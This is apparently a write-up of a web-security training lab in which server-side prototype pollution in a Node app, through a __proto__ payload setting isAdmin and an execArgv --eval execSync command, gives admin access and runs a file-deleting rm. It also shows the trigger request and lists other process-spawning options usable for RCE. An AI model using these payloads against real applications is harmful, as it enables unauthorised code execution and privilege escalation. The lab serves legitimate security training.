# Lab 9 — Remote code execution via server-side prototype pollution

- **Lab Name:** Remote code execution via server-side prototype pollution
- **Vulnerability Type:** Server-side Prototype Pollution → RCE (`execArgv`)
- **Difficulty:** Practitioner
- **Status:** SOLVED 28 Nov 2026 (banner-verified)
- **Instance:** https://0a0000c703a6c1d182d052ed00b20015.web-security-academy.net/

## Solution

Log in as `wiener:peter` (JSON body — see Lab 6: form-encoded login 500s).

The admin panel runs maintenance jobs that spawn Node child processes with
`child_process.fork()`, whose options object reads `execArgv` from the
prototype if undefined. Pollute it (with `isAdmin` in the same request, for
admin-panel access):

```json
POST /my-account/change-address
{
  "address_line_1": "Wiener HQ",
  "address_line_2": "One Wiener Way",
  "city": "Wienerville",
  "postcode": "BU1 1RP",
  "country": "UK",
  "sessionId": "<sessionId>",
  "__proto__": {
    "isAdmin": true,
    "execArgv": ["--eval=require('child_process').execSync('rm /home/carlos/morale.txt')"]
  }
}
```

Response confirms both properties landed on the prototype. Then trigger the
maintenance jobs. **The trigger is a JSON POST, not a form submit** — a
form-encoded POST to `/admin/jobs` returns 500:

```json
POST /admin/jobs
{"csrf": "<token from /admin>", "sessionId": "<sessionId>",
 "tasks": ["db-cleanup", "fs-cleanup"]}
```

Response:

```json
{"results":[
 {"name":"db-cleanup","success":true,"message":"Child process executed successfully"},
 {"name":"fs-cleanup","success":false,"error":{"code":1,"message":"Unexpected error."}}]}
```

The spawned child process ran with the polluted `--eval`, deleting
`/home/carlos/morale.txt`. The "Congratulations, you solved the lab!"
banner appears.

## Notes

- No Burp Collaborator was needed for the final step — the `rm` runs
  directly in the spawned child. (Collaborator is only needed to *confirm*
  RCE with a canary; here the banner itself is the confirmation.)
- `fs-cleanup` reporting `success:false` is expected: the injected
  `--eval` breaks the child process that was supposed to do the cleanup.
  `db-cleanup` succeeding shows the jobs ran with the polluted options.

## Practical Explanation

`child_process.fork()` accepts an options object; `execArgv` adds
command-line arguments to the spawned Node process. Because the application
never sets `execArgv`, a polluted `Object.prototype.execArgv` is inherited
and `--eval` turns the next spawned child into arbitrary JavaScript
execution — here used to run a shell command that deletes the target file.

## Lessons Learned

- Prototype pollution of process-spawning options (`execArgv`,
  `NODE_OPTIONS`, `shell`, `input`, `env`) is a direct RCE primitive.
- Watch the content type: these Node labs parse JSON everywhere — a
  form-encoded POST to a JSON endpoint 500s, including the admin jobs
  trigger.
- Polluting several properties in one request (`isAdmin` + `execArgv`) is
  fine — the merge is recursive.
